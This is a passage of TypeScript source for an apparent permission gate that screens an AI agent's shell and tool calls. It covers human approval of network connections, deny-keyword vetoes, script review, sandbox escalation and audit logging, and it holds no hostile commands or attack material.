  /** Whether the independent Permissive tier is active (single front switch). */
  get permissive(): boolean {
    return this.permissiveEnabled
  }

  /** Backend approval strategy booleans active when Permissive is on. */
  get permissiveStrategies(): Readonly<PermissiveStrategies> {
    return this.strategies
  }

  artifactCount(): number {
    return this.artifacts.snapshot()
  }

  /** The decision-event feed (undefined when event recording is disabled). */
  get eventLog(): EventLog | undefined {
    return this.events
  }

  /** The snapshot directory backing diff/revert (undefined when disabled). */
  get snapshotDir(): string | undefined {
    return this.options.snapshotsDir
  }

  /** Learning candidates currently awaiting settlement (diagnostics/tests). */
  pendingCount(): number {
    return this.pending.size
  }

  /** Deep read-only view of the learning state (diagnostics/tests). */
  learningSnapshot(): ReturnType<RiskLearning['snapshot']> {
    return this.learning.snapshot()
  }

  private ctxFor(exec: ToolExecutionLike): ToolCallContext {
    const cwd = cwdOf(exec) ?? process.cwd()
    return {
      tool: exec.name,
      args: exec.arguments ?? {},
      commandText:
        exec.commandText ?? (typeof exec.arguments.command === 'string' ? exec.arguments.command : undefined),
      cwd,
      // The workspace root (the session's cwd). The write-path override in
      // `decideRules` uses this to determine whether a write/edit target is
      // inside the workspace or outside it.
      home: cwdOf(exec),
      // The real user directory — distinct from `home` above, which is the workspace
      // root. A declared credential path is written `~/.myco/vault.token`, and expanding
      // that against the workspace would silently protect nothing.
      userHome: homedir(),
      caseInsensitive: this.options.caseInsensitivePaths ?? true,
      dshHome: this.options.dshHome,
      credentialPaths: this.liveCredentialPaths(),
      allowProtectedBranchPush: this.liveAllowProtectedBranchPush(),
      credWriteExempt: this.options.readCredWriteExemptFamilies?.() ?? [],
      scanKeys: this.liveScanKeys(),
      agentCandidates: extractAgentCandidates(exec),
    }
  }

  // ─── Network seam (T2.11) ───────────────────────────────────────────

  /**
   * Register a shell execution as in-flight so a proxy-layer block made by its
   * child process can be attributed back to the session — and therefore ride
   * the interactive approval seam. Called when the gate lets a shell call run;
   * {@link endShellExecution} removes it.
   */
  beginShellExecution(exec: ToolExecutionLike): void {
    if (!isShellToolName(exec.name)) return
    const key = this.shellKeyOf(exec)
    this.inFlightShells.set(key, {
      key,
      tool: exec.name,
      callId: exec.callId,
      agent: exec.agent,
      sessionId: sessionIdOf(exec),
      signal: exec.signal,
      at: Date.now(),
    })
  }

  /** Remove a shell execution from the in-flight table (its tool call settled). */
  endShellExecution(exec: ToolExecutionLike): void {
    if (!isShellToolName(exec.name)) return
    this.inFlightShells.delete(this.shellKeyOf(exec))
  }

  /** Drop every in-flight entry (dispose / session teardown). */
  clearShellExecutions(): void {
    this.inFlightShells.clear()
  }

  /**
   * The newest live in-flight shell execution, for proxy-layer attribution.
   * Stale entries (a shell that never reported a result) are expired here so a
   * long-dead call can never authorize a later connection.
   */
  currentAttribution(): ShellAttribution | undefined {
    const now = Date.now()
    let newest: InFlightShell | undefined
    for (const entry of this.inFlightShells.values()) {
      if (now - entry.at > IN_FLIGHT_SHELL_TTL_MS) {
        this.inFlightShells.delete(entry.key)
        continue
      }
      // An aborted call was cancelled or rejected: it will never run, so it
      // must not authorize a connection made by some later command.
      if (entry.signal?.aborted === true) {
        this.inFlightShells.delete(entry.key)
        continue
      }
      if (newest === undefined || entry.at >= newest.at) newest = entry
    }
    if (newest === undefined) return undefined
    return {
      tool: newest.tool,
      ...(newest.callId !== undefined ? { callId: newest.callId } : {}),
      ...(newest.agent !== undefined ? { agent: newest.agent } : {}),
      sessionId: newest.sessionId,
      ...(newest.signal !== undefined ? { signal: newest.signal } : {}),
    }
  }

  /** A stable per-execution key: the host call id, else an object-keyed fallback. */
  private shellKeyOf(exec: ToolExecutionLike): string {
    const cached = this.shellKeys.get(exec as object)
    if (cached !== undefined) return cached
    const key = typeof exec.callId === 'string' && exec.callId !== ''
      ? `call:${exec.callId}`
      : `exec:${sessionIdOf(exec)}:${exec.name}:${++this.shellSeq}`
    this.shellKeys.set(exec as object, key)
    return key
  }

  /**
   * Ask the human to allow one network target, on behalf of the attributed
   * shell execution. Returns `'allow'` only for an explicit `allowed-once`;
   * every other outcome (rejection, cancellation, timeout, no answerer)
   * fails closed to `'deny'`.
   *
   * The approval seam requires an open turn — the durable audit pair must be
   * enclosed by the log's commit boundary — which holds here because the ask
   * happens *while* the shell tool call is executing.
   */
  async askNetwork(target: NetworkTarget, reason: string, timeoutMs: number): Promise<'allow' | 'deny'> {
    // The reason is built by callers from the target and the rule text, and it goes
    // to the human's popup *and* the audit mirror — so anything credential-shaped
    // in it is masked here, once, rather than in each caller. The grant key below
    // still uses the raw target, so session memory is unaffected.
    const shown = redactCommandText(reason)
    const attribution = this.currentAttribution()
    if (attribution === undefined || attribution.agent === undefined) {
      // Unattributable traffic cannot ride the approval seam — fail closed.
      this.auditNetworkAsk(target, 'deny', 'no in-flight shell to attribute the connection to', undefined)
      return 'deny'
    }

    // A session already allowed this exact target: honour it without asking.
    const grantKey = networkGrantKey(attribution.sessionId, target)
    if (this.networkGrants.has(grantKey)) {
      return 'allow'
    }

    const requester = this.options.requestApproval
    if (requester === undefined) {
      this.auditNetworkAsk(target, 'deny', 'no approval service available', attribution)
      return 'deny'
    }

    const controller = new AbortController()
    let timer: ReturnType<typeof setTimeout> | undefined
    // The timeout is raced, not merely signalled. `abort()` only *asks* the
    // callee to withdraw the question; a callee that ignores the signal would
    // otherwise leave this await pending forever and hang the CONNECT. The
    // race guarantees the wait settles no matter what the seam does.
    const timedOut = new Promise<ApprovalOutcomeLike>((resolve) => {
      timer = setTimeout(() => {
        controller.abort()
        resolve('unavailable')
      }, Math.max(1, timeoutMs))
    })
    let outcome: ApprovalOutcomeLike = 'unavailable'
    try {
      outcome = await Promise.race([
        requester({
          agent: attribution.agent,
          toolName: attribution.tool,
          ...(attribution.callId !== undefined ? { callId: attribution.callId } : {}),
          reason: shown,
          // Presentation-only, never persisted into the audit pair. The raw
          // `reason` is written for the rule layer; this says who asked and what
          // each button costs, which is what a person actually needs to decide.
          displayReason: {
            en: `${shown}\nAsked by a subprocess of tool "${attribution.tool}"`
              + `${attribution.callId === undefined ? '' : ` (call ${attribution.callId})`} on its way out.`
              + ' Denying blocks this connection only; allowing is remembered for this session, not globally.',
          },
          signal: controller.signal,
        }),
        timedOut,
      ])
    } catch {
      // A seam failure (e.g. no open turn) is never an allow.
      outcome = 'unavailable'
    } finally {
      if (timer !== undefined) clearTimeout(timer)
    }

    if (outcome === 'allowed-once') {
      // Remember it for this session so one command making many connections
      // does not prompt once per connection.
      this.networkGrants.set(grantKey, Date.now() + this.networkGrantTtlMs)
      this.auditNetworkAsk(target, 'allow', 'approved by the human (session grant)', attribution)
      return 'allow'
    }
    this.auditNetworkAsk(target, 'deny', `approval seam returned ${outcome}`, attribution)
    return 'deny'
  }

  /** Record one network escalation outcome in the audit mirror + event feed. */
  private auditNetworkAsk(
    target: NetworkTarget,
    verdict: 'allow' | 'deny',
    reason: string,
    attribution: ShellAttribution | undefined,
  ): void {
    const now = Date.now()
    const tool = attribution?.tool ?? 'subprocess'
    const detail = `network ${verdict === 'allow' ? 'allowed' : 'denied'} ${target.scheme ?? '?'}://${target.host}${target.port !== undefined ? `:${target.port}` : ''} — ${reason}`
    try {
      this.audit.append(makeEntry({
        callId: randomId(),
        tool,
        outcome: verdict === 'allow' ? 'allow' : 'deny',
        source: 'rule',
        reason: detail,
        at: now,
      }))
    } catch {
      // Auditing must never influence the verdict.
    }
    if (this.events !== undefined && attribution?.sessionId !== undefined) {
      try {
        this.events.append({
          sessionId: attribution.sessionId,
          tool,
          kind: verdict === 'allow' ? 'auto' : 'deny',
          reason: detail,
          verdict: 'network-ask',
        })
      } catch {
        // Same: the feed is best-effort.
      }
    }
  }

  /** The compiled ruleset (read-only view for network module). */
  get compiledRuleset(): CompiledRuleset {
    return this.ruleset
  }

  // ─── AppContainer sandbox seam (goal 2) ─────────────────────────────
  /**
   * The sandbox hook installed by the plugin: gate-aware, fail-closed rewrite
   * of an allowed shell call. Undefined → the feature is off entirely.
   */
  private sandboxHook: ((exec: ToolExecutionLike) => Promise<SandboxRewriteOutcome | undefined>) | undefined

  /** Install/clear the sandbox rewrite hook (plugin wiring). */
  setSandboxHook(hook: ((exec: ToolExecutionLike) => Promise<SandboxRewriteOutcome | undefined>) | undefined): void {
    this.sandboxHook = hook
  }

  /**
   * Gate-aware sandbox rewrite for the pre-execute waterfall's allow path.
   * Mirrors {@link decideExecution}'s stand-down: outside the gate's presets
   * the sandbox must not silently confine either — same scope, same fence.
   * Returns undefined when not applicable.
   */
  async sandboxRewrite(exec: ToolExecutionLike): Promise<SandboxRewriteOutcome | undefined> {
    const hook = this.sandboxHook
    if (hook === undefined) return undefined
    if (!this.gateActive(this.presetOf(exec))) return undefined
    return hook(exec)
  }

  private liveRiskLearning(): RiskLearningState {
    const read = this.options.readRiskLearning
    if (read !== undefined) return read()
    return { enabled: this.options.riskLearning ?? false, threshold: this.options.riskThreshold ?? 3 }
  }

  private liveRiskSediment(): boolean {
    const read = this.options.readRiskSediment
    return read !== undefined ? read() : (this.options.riskSediment ?? true)
  }

  private liveClassifySource(): 'custom' | 'host' {
    const read = this.options.readClassifySource
    return read !== undefined ? read() : 'custom'
  }

  /** The host model-group selection, or undefined when unusable. */
  private hostModel(): HostModelSelection | undefined {
    const sel = this.options.readHostModel?.()
    return sel !== undefined && sel.provider !== '' && sel.model !== '' ? sel : undefined
  }

  /**
   * Reasoning effort for host reviews. `undefined` **omits** the field so the host
   * model configuration decides; the old hardcoded `'off'` was rejected by host
   * validation for models whose advertised efforts exclude it (issue #8).
   */
  private hostEffort(): string | undefined {
    const effort = this.options.readClassifyEffort?.()
    return typeof effort === 'string' && effort !== '' ? effort : undefined
  }

  private livePermissive(): PermissiveState {
    return this.options.readPermissive !== undefined
      ? this.options.readPermissive()
      : { enabled: this.permissiveEnabled, strategies: this.strategies }
  }

  /** Whether YOLO mode is live (never human-confirm). */
  isYolo(): boolean {
    return this.options.readYolo !== undefined ? this.options.readYolo() : (this.options.yolo ?? false)
  }

  /**
   * Whether the YOLO tier should stop blocking on "target unpinnable" alone.
   * Default false: 5.4.3 behaviour, one switch away.
   */
  private liveYoloWorkspaceExempt(): boolean {
    return this.options.readYoloWorkspaceExempt !== undefined
      ? this.options.readYoloWorkspaceExempt()
      : (this.options.yoloWorkspaceExempt ?? false)
  }

  /**
   * The one narrowing the exemption is allowed to make: the call is ordinary and visible,
   * only its *location* was unpinnable, and everything it names is inside the workspace.
   * Delete, remote write, invisible content, P0/irreversible and unlearnable acts are all
   * refused here — this method can only *skip* the opaque signal, never clear a danger.
   */
  private yoloExemptsLocation(ctx: AskContext): boolean {
    return this.liveYoloWorkspaceExempt()
      && ctx.opaqueKind === 'location'
      && ctx.targetKind !== 'delete'
      && ctx.targetKind !== 'remote-write'
      && !ctx.irreversible
      && !ctx.unlearnable
      && ctx.workspaceBound === true
      // `workspaceBound` is lexical (the shared module cannot touch the filesystem); the
      // relaxation also has to survive link resolution, so a link inside the workspace
      // that points outside is still refused here.
      && pathsRealInsideWorkspace(ctx.workspaceRoot, ctx.files ?? [])
  }

  /** Whether degraded review is live (no reviewer ⇒ rule-only gate). */
  isRulesFallback(): boolean {
    return this.options.readRulesFallback !== undefined
      ? this.options.readRulesFallback()
      : (this.options.rulesFallback ?? false)
  }

  /** Whether script-body review is live (default on). */
  isScriptReview(): boolean {
    return this.options.readScriptReview !== undefined
      ? this.options.readScriptReview()
      : (this.options.scriptReview ?? true)
  }

  /**
   * Per-argument character ceiling the grader payload is redacted with (issue #12).
   * A long read-only command used to fold to a hash marker at the old 200-char
   * default; the live setting raises it, and anything invalid/unset falls back to
   * the module default rather than letting a bad value loosen the bound.
   */
  private graderArgMaxChars(): number {
    const n = this.options.readGraderArgMaxChars?.()
    return typeof n === 'number' && Number.isFinite(n) && n >= 1 ? Math.floor(n) : DEFAULT_MAX_ARG_CHARS
  }

  /**
   * The scripts one call will run, read for review.
   *
   * `bash ./clean-home.sh` names a file; the operation is inside it. So the body is
   * fetched (bounded, never executing anything) and handed to the same three reviewers
   * the rest of the call is: the deterministic nets judge it (an irreversible body is
   * `I` no model may clear), the grader is shown it (`script_contents`), and the human
   * card says it was attached. When *every* named script was read, the call is no longer
   * an unreadable payload — that is what lifts a workspace-outside script run out of the
   * `U` tier instead of parking it as unknowable.
   *
   * Best-effort by construction: any read problem yields "nothing attached", which the
   * tier machinery already treats as opaque. It must never throw into the decision path.
   */
  private scriptReviewFor(exec: ToolExecutionLike, workspace: string | undefined): Pick<AskContext, 'scriptContents' | 'scriptsCovered'> {
    if (!this.isScriptReview()) return {}
    try {
      const args = (exec.arguments ?? {}) as Record<string, unknown>
      const text = typeof exec.commandText === 'string' && exec.commandText !== ''
        ? exec.commandText
        : (typeof args.command === 'string' ? args.command : (typeof args.cmd === 'string' ? args.cmd : ''))
      if (text === '') return {}
      const refs = scriptRefs(text)
      if (refs.length === 0) return {}
      const contents = readScriptContents(refs, workspace ?? process.cwd())
      if (contents.length === 0) return {}
      return { scriptContents: contents, scriptsCovered: scriptsFullyCovered(refs, contents) }
    } catch {
      return {}
    }
  }

  /**
   * Whether a risk grader is reachable: an injected hook, the host `llm` service in
   * host mode, or a configured custom endpoint. When false, YOLO decides purely on the
   * deterministic danger signal (fail-open for a non-dangerous ask).
   */
  private classifierUsable(): boolean {
    if (this.options.riskHook !== undefined) return true
    if (this.liveClassifySource() === 'host' && this.options.hostLlm !== undefined) return true
    const cfg = this.options.readClassifyConfig?.()
    return cfg?.endpoint !== undefined && cfg?.endpoint !== '' && cfg?.model !== undefined && cfg?.model !== ''
  }

  /**
   * The session's selected permission preset, folded from its event log. The
   * fold is cached on the log's length plus the identity of its last event: a
   * session's log only appends, so an unchanged tail means the last
   * `permission/preset` event is unchanged too. Tail identity — rather than the
   * array's — is the key because DSH 0.1.2's snapshot accessor returns a fresh
   * array over the same frozen events on every read.
   */
  private presetOf(exec: ToolExecutionLike): string | undefined {
    const events = sessionEventsOf(exec)
    const length = events?.length ?? -1
    const last = length > 0 ? events?.[length - 1] : undefined
    const cached = this.presetCache
    if (cached !== undefined && cached.length === length && cached.last === last) return cached.preset
    const preset = permissionPresetOf(events)
    this.presetCache = { length, last, preset }
    return preset
  }

  /**
   * Whether this gate is active for one call at all.
   *
   * The gate owns an independent permission tier, so it only acts while that
   * tier (or another preset the user listed in `gatePresets`) is selected.
   * Outside it the gate stands down completely — no allow, no ask, no deny, no
   * P0 hard-deny — because the selected tier's own policy governs the session:
   * `danger-full-access` means "full access without approval prompts", where a
   * forwarded ask can only fail (the approval seam rejects before any answerer
   * runs) and a hard-deny would silently overrule the tier the user chose.
   *
   * P0 is therefore monotonic only WITHIN the gate's scope, not across every
   * preset. {@link announceStandDown} makes that visible instead of silent.
   */
  private gateActive(preset: string | undefined): boolean {
    return presetInScope(preset, this.gatePresets)
  }

  /**
   * Record one `stand-down` event the first time a session is observed with a
   * preset outside {@link gatePresets}, and again whenever that preset changes.
   *
   * Per-call silence is what makes a stand-down dangerous: the tool call looks
   * exactly like a call the gate inspected and allowed. One event per
   * transition is enough to say otherwise, and keeps the feed (and the
   * `events.jsonl` append) proportional to preset changes rather than to call
   * volume.
   *
   * The event is a NOTICE, not a decision: it carries no allow/deny meaning,
   * and the call it was observed on is still settled entirely by the selected
   * tier. `verdict: 'stand-down'` labels it for the history view.
   */
  private announceStandDown(exec: ToolExecutionLike, preset: string | undefined): void {
    const sessionId = sessionIdOf(exec)
    const announced = preset ?? ''
    if (this.standDownAnnounced.get(sessionId) === announced) return
    this.standDownAnnounced.set(sessionId, announced)
    const scope = this.gatePresets.includes('*') ? 'every preset' : this.gatePresets.join(', ')
    const named = preset === undefined ? 'no permission/preset recorded' : `"${preset}"`
    this.recordEvent(
      exec,
      'stand-down',
      `perm-gate is INACTIVE: the session permission preset is ${named} and the gate scope is ${scope}. `
        + 'No P0 hard-deny, no rule, no ask and no allow is evaluated for any call in this session — '
        + 'the selected tier\'s own policy governs. Select a preset in the gate scope to re-arm it.',
      { verdict: 'stand-down' },
    )
  }

  /**
   * Whether an `ask` produced while the gate is active can actually reach a
   * human. Under `approval: never` the DSH approval seam returns `rejected`
   * before any answerer runs, so such an ask degrades to passthrough.
   *
   * The reader is an optional duck-typed seam (the host half probes a PRIVATE
   * approval-service method, identical in DSH 0.1.1-rc.2 and 0.1.2-rc.1). A
   * throwing reader must not kill the decision path: "unknown" is treated as
   * answerable, so the ask stands and the approval seam decides.
   */
  private askAnswerable(exec: ToolExecutionLike): boolean {
    try {
      return this.options.readApprovalPolicy?.(exec) !== 'never'
    } catch {
      return true
    }
  }

  /** Effective deny-keyword blacklist: the live namespace override or the preset.
   * An empty override is treated as "no meaningful override" (the blacklist is
   * protective and stays on); schemastery materializes unset arrays as `[]`. */
  private liveDenyKeywords(): readonly string[] {
    const read = this.options.readDenyKeywords
    const override = read !== undefined ? read() : undefined
    const base = Array.isArray(override) && override.length > 0 ? override : DEFAULT_DENY_KEYWORDS
    // Extras append, never replace, and the result is de-duplicated: listing the same
    // word twice should not read as two distinct protections in the audit.
    const extraRead = this.options.readDenyKeywordsExtra
    const extra = extraRead !== undefined ? extraRead() : (this.options.denyKeywordsExtra ?? [])
    if (!Array.isArray(extra) || extra.length === 0) return base
    const appended = extra.map((k) => String(k).trim()).filter((k) => k !== '')
    return appended.length === 0 ? base : [...new Set([...base, ...appended])]
  }

  /**
   * The push-floor opt-out, read live so the settings toggle lands on the next call.
   * `PUSH_FLOOR_KEYWORDS` are the flat blacklist entries that encode the same intent as
   * the P0 protected-branch floor; the opt-out exempts exactly these, nothing more.
   */
  private liveAllowProtectedBranchPush(): boolean {
    return this.options.readAllowProtectedBranchPush?.() ?? this.options.allowProtectedBranchPush ?? false
  }

  /**
   * The tool names skipped by the deny-keyword layer ONLY (issue #11). Read live so a
   * settings-card edit lands on the next call. `undefined` from the reader (or an absent
   * reader) falls back to the preset; an explicit empty array means "exempt nothing" and
   * restores the scan-everything behaviour.
   */
  private liveDenyKeywordExemptTools(): ReadonlySet<string> {
    const read = this.options.readDenyKeywordExemptTools
    const list = read !== undefined
      ? (read() ?? DEFAULT_DENY_KEYWORD_EXEMPT_TOOLS)
      : (this.options.denyKeywordExemptTools ?? DEFAULT_DENY_KEYWORD_EXEMPT_TOOLS)
    return new Set(Array.isArray(list) ? list.filter((s): s is string => typeof s === 'string' && s.trim() !== '') : [])
  }

  private effectiveDenyKeywords(): readonly string[] {
    const keywords = this.liveDenyKeywords()
    if (!this.liveAllowProtectedBranchPush()) return keywords
    return keywords.filter((k) => !PUSH_FLOOR_KEYWORDS.has(String(k).trim()))
  }

  /** The user-declared credential paths, as configured (may be empty). */
  private liveCredentialPaths(): readonly string[] {
    const read = this.options.readCredentialPaths
    const list = read !== undefined ? read() : (this.options.credentialPaths ?? [])
    return Array.isArray(list) ? list : []
  }

  /**
   * The configured additions to the two argument-key sets, or `undefined` when nothing was
   * configured so `scan-text` keeps its built-in pair without rebuilding anything.
   *
   * Read per call: both settings are volatile, and a scan rule that only applies after a
   * reload is a scan rule nobody can reason about while debugging a false positive.
   */
  private liveScanKeys(): ScanKeyPolicy | undefined {
    const readContent = this.options.readExtraContentArgKeys
    const readOperation = this.options.readExtraOperationArgKeys
    const content = readContent !== undefined ? readContent() : (this.options.extraContentArgKeys ?? [])
    const operation = readOperation !== undefined ? readOperation() : (this.options.extraOperationArgKeys ?? [])
    const clean = (list: readonly string[] | undefined): readonly string[] | undefined =>
      Array.isArray(list) && list.length > 0 ? list : undefined
    const c = clean(content)
    const o = clean(operation)
    return c === undefined && o === undefined ? undefined : { ...(c === undefined ? {} : { content: c }), ...(o === undefined ? {} : { operation: o }) }
  }

  /**
   * The preset deny-keyword layer (inherited from dsh-approval-gate): a keyword
   * hit over the call's command/argument text vetoes it with `deny` before any
   * allow path (deny wins over allow). Purely additive to P0 — it can only ever
   * deny, never widen. Matching is boundary-aware and skips document bodies, so
   * a keyword can no longer veto an unrelated identifier or a file's text.
   *
   * Decoded layers are scanned too (B6 wiring). An `-EncodedCommand` blob is
   * invisible to every keyword below, and this layer — unlike P0 — is a blacklist
   * the user edits, so "the text you told me to refuse is in there" is exactly
   * what it should be able to say. Only variants the visible command really hands
   * to an execution primitive qualify, and no decoded text is written back to the
   * call, the reason, or the event: the reason names the keyword, never the blob.
   */
  private denyKeywordHit(exec: ToolExecutionLike): string | undefined {
    // issue #11: a code-mode wrapper's `code` body is other tools' document text, so a
    // keyword hit on that prose is a false positive. Exempt the whole tool from THIS
    // layer only — P0 (runs earlier, never here), the credential pre-screen and the
    // explicit `deny:` rules are untouched, and an exempted tool gains no auto-allow.
    if (this.liveDenyKeywordExemptTools().has(exec.name)) return undefined
    const keywords = this.effectiveDenyKeywords()
    if (keywords.length === 0) return undefined
    const text = keywordScanText(exec.name, exec.arguments ?? {}, exec.commandText, this.liveScanKeys())
    if (text === '') return undefined
    const haystacks = [text]
    if (typeof exec.commandText === 'string' && exec.commandText !== '') {
      for (const variant of executableVariants(normalizeCommandText(exec.commandText))) {
        if (!haystacks.includes(variant)) haystacks.push(variant)
      }
    }
    for (const keyword of keywords) {
      if (String(keyword).trim() === '') continue
      const matcher = keywordMatcher(String(keyword))
      if (haystacks.some((h) => matcher.test(h))) return keyword
    }
    return undefined
  }

  /**
   * Record one decision event on the feed. `verdict` labels the decision path
   * for the history view; `files` (defaulted from the call itself) drives the
   * snapshot/diff/revert chain, and `baseDir` resolves relative paths.
   */
  private recordEvent(
    exec: ToolExecutionLike,
    kind: GateEvent['kind'],
    reason: string,
    extra: {
      risk?: string
      verdict?: string
      justification?: string
      category?: string
      files?: readonly string[]
      learningCount?: number
      threshold?: number
      inputDigest?: string
      promptVersion?: string
      humanBrief?: string
      humanCommand?: string
      doubtKinds?: readonly string[]
    } = {},
  ): void {
    this.events?.append({
      sessionId: sessionIdOf(exec),
      tool: exec.name,
      kind,
      risk: extra.risk,
      reason,
      verdict: extra.verdict,
      justification: extra.justification ?? reason,
      category: extra.category,
      files: extra.files ?? eventFiles(exec),
      learningCount: extra.learningCount,
      threshold: extra.threshold,
      inputDigest: extra.inputDigest,
      promptVersion: extra.promptVersion,
      humanBrief: extra.humanBrief,
      humanCommand: extra.humanCommand,
      doubtKinds: extra.doubtKinds,
      baseDir: cwdOf(exec),
    })
  }

  /** The correlation key of one ask: its call id, or a canonical call fingerprint. */
  private askKey(exec: ToolExecutionLike): string {
    return typeof exec.callId === 'string' && exec.callId !== ''
      ? `id:${exec.callId}`
      : `fp:${canonicalizeCall(exec.name, exec.arguments ?? {})}`
  }

  /** Remember one ask so either settlement channel can record its terminal answer. */
  private trackAsk(exec: ToolExecutionLike, reason: string, learningKey?: string, askCtx?: AskContext): void {
    if (this.pendingAsks.size >= PENDING_CAP) {
      // Evicting the oldest pending ask silently loses a human decision that was
      // never given: the call settles through `tools/result` against no tracked
      // ask, so it reads as an unanswered approval. Count it and audit it, because
      // more popup traffic makes this the failure mode most likely to bite.
      const oldest = this.pendingAsks.keys().next()
      if (!oldest.done) {
        const dropped = this.pendingAsks.get(oldest.value)
        this.pendingAsks.delete(oldest.value)
        this.recordAskEviction(oldest.value, dropped)
      }
    }
    // Generate a synthetic snapshot ID since we no longer record 'ask' events
    // (they'd pollute the approval record). Snapshots are keyed by this ID.
    const now = typeof this.options.now === 'function' ? this.options.now : Date.now
    const snapshotId = now()
    const pending: PendingAsk = {
      reason,
      tool: exec.name,
      sessionId: sessionIdOf(exec),
      files: eventFiles(exec),
      baseDir: cwdOf(exec),
      snapshotId,
      learningKey,
      ...(askCtx === undefined
        ? {}
        : {
          humanBrief: humanBrief(askCtx, 'en'),
          humanCommand: humanCommand(askCtx),
          doubtKinds: askDoubtKinds(askCtx),
        }),
    }
    this.pendingAsks.set(this.askKey(exec), pending)
    // Save pre-change snapshots so the review page can diff/revert later.
    if (pending.files.length > 0 && this.snapshotDir) {
      try {
        saveEventSnapshots(this.snapshotDir, snapshotId, pending.files, pending.baseDir, pending.sessionId, now)
      } catch { /* best-effort */ }
    }
  }

  /** Drop one tracked ask without recording it (the call never needed a human). */
  private untrackAsk(exec: ToolExecutionLike): void {
    this.pendingAsks.delete(this.askKey(exec))
  }

  /**
   * Record that a pending ask was evicted by capacity, so "the popup never came
   * back" is diagnosable instead of silent. Audited rather than fed to the event
   * feed: no new event `kind` is introduced, so nothing can be mis-rendered as an
   * allow by `presentation()`'s default branch.
   */
  private recordAskEviction(key: string, dropped: PendingAsk | undefined): void {
    this.askEvictions += 1
    const detail = { key, tool: dropped?.tool ?? 'unknown', reason: dropped?.reason ?? '' }
    this.lastAskEviction = detail
    const now = typeof this.options.now === 'function' ? this.options.now : Date.now
    this.audit.append(makeEntry({
      callId: key,
      tool: detail.tool,
      outcome: 'ask',
      source: 'default',
      reason: `pending-ask capacity: evicted the oldest unanswered ask (${this.askEvictions} total, cap ${PENDING_CAP})`,
      at: now(),
    }))
  }

  /** Asks currently awaiting a terminal answer (diagnostics/tests). */
  pendingAskCount(): number {
    return this.pendingAsks.size
  }

  /**
   * Pending-ask capacity health: how many asks are in flight, the cap, and how
   * many have been evicted. Surfaces the case where the gate asks more than it can
   * track, which otherwise looks identical to a lost approval.
   */
  pendingAskStats(): { size: number, cap: number, evictions: number, lastEviction?: { key: string, tool: string, reason: string } } {
    return {
      size: this.pendingAsks.size,
      cap: PENDING_CAP,
      evictions: this.askEvictions,
      ...(this.lastAskEviction === undefined ? {} : { lastEviction: this.lastAskEviction }),
    }
  }

  private askEvictions = 0
  private lastAskEviction: { key: string, tool: string, reason: string } | undefined

  /**
   * Remember that the gate positively allowed one call, so an approval raised from
   * inside that same call can be answered from this verdict.
   *
   * Only real allow decisions reach here: a `gateActive` stand-down returns before
   * any decision, and the `approval: never` passthrough is a degradation rather
   * than an approval, so neither may widen the call's privilege.
   */
  private clearCall(exec: ToolExecutionLike, reason: string, verdict: string, source: DecisionSource): void {
    const callId = typeof exec.callId === 'string' ? exec.callId : ''
    if (callId === '') return
    if (this.cleared.size >= CLEARED_CALL_CAP) {
      const oldest = this.cleared.keys().next()
      if (!oldest.done) this.cleared.delete(oldest.value)
    }
    const now = typeof this.options.now === 'function' ? this.options.now : Date.now
    this.cleared.set(callId, {
      tool: exec.name,
      reason,
      verdict,
      source,
      sessionId: sessionIdOf(exec),
      files: eventFiles(exec),
      baseDir: cwdOf(exec),
      at: now(),
    })
  }

  /** Drop one clearance (the call settled; nothing more can be asked from it). */
  private forgetCleared(callId: string): void {
    if (callId !== '') this.cleared.delete(callId)
  }

  /** Clearances retained right now (diagnostics/tests). */
  clearedCallCount(): number {
    return this.cleared.size
  }

  /**
   * Answer an in-call approval from the verdict that already cleared the call.
   *
   * The sandbox escalation is raised by `approveEscalation` from *inside* a shell
   * or filesystem tool body — after `tools/pre-execute` settled — so the gate's
   * allow never reaches it and a call the gate auto-allowed would still prompt the
   * human for the privilege widening. Answering it here keeps the tier's contract:
   * one decision per call.
   *
   * Returns `undefined` for every request that is not an escalation of a call this
   * gate positively cleared, which delegates to the human unchanged (fail-closed).
   *
   * @param req - the `approval/request` payload (tool name, call id, reason).
   * @returns `allowed-once` when the gate owns the answer, else `undefined`.
   */
  answerEscalation(req: ApprovalRequestLike | null | undefined): ApprovalOutcomeLike | undefined {
    const permissive = this.livePermissive()
    if (!permissive.enabled || !permissive.strategies.trustEscalation) return undefined
    const callId = typeof req?.callId === 'string' ? req.callId : ''
    if (callId === '') return undefined
    const target = SANDBOX_ESCALATION_REASON.exec(
      typeof req?.reason === 'string' ? req.reason : '',
    )?.[1]
    if (target === undefined) return undefined
    const cleared = this.cleared.get(callId)
    if (cleared === undefined) return undefined
    if (typeof req?.toolName === 'string' && req.toolName !== '' && req.toolName !== cleared.tool) return undefined
    const now = typeof this.options.now === 'function' ? this.options.now : Date.now
    if (now() - cleared.at > CLEARED_CALL_TTL_MS) {
      this.cleared.delete(callId)
      return undefined
    }

    const reason = `sandbox escalation to ${target} auto-allowed: the gate cleared this call (${cleared.verdict})`
    this.audit.append(makeEntry({ callId: randomId(), tool: cleared.tool, outcome: 'allow', source: cleared.source, reason, at: now() }))
    this.events?.append({
      sessionId: cleared.sessionId,
      tool: cleared.tool,
      kind: 'auto',
      reason,
      verdict: 'escalation-auto',
      justification: cleared.reason,
      mode: target,
      files: cleared.files,
      baseDir: cleared.baseDir,
    })
    return 'allowed-once'
  }

  /** Get one pending ask by its key (diagnostics/tests only). */
  getPendingAsk(key: string): PendingAsk | undefined {
    return this.pendingAsks.get(key)
  }

  /**
   * Decide one tool call. Returns a decision to veto (`deny`/`ask`) or
   * undefined to delegate via `next()` (allow / passthrough). Always records an
   * audit entry and a decision event. Grant consumption happens inside
   * {@link decide}; a call that targets a different fingerprint than any minted
   * grant no-ops. An `ask` verdict may afterwards be refined by
   * {@link refineAsk} (LLM risk grading + verdict learning) before it reaches
   * the human seam.
   */
  decideExecution(exec: ToolExecutionLike): PreToolDecisionLike | undefined {
    // The gate is scoped to its own tier(s): anywhere else it stands down
    // entirely and decides nothing (the session's selected tier owns the call).
    // The stand-down is announced ONCE per (session, preset) transition — the
    // call's outcome is unchanged, but the user must be able to see that the
    // gate — including P0 hard-deny — is inactive; a silent stand-down reads as
    // "the gate looked at this and allowed it".
    const preset = this.presetOf(exec)
    if (!this.gateActive(preset)) {
      this.announceStandDown(exec, preset)
      return undefined
    }

    const callId = randomId()

    // Preset deny-keyword layer (deny wins over allow): a dangerous-keyword hit
    // vetoes before grants / rules / LLM. Additive deny only — P0 semantics are
    // untouched and every later stage stays behind this veto.
    const keyword = this.denyKeywordHit(exec)
    if (keyword !== undefined) {
      const reason = `deny-keyword: matches blacklist entry "${keyword}"`
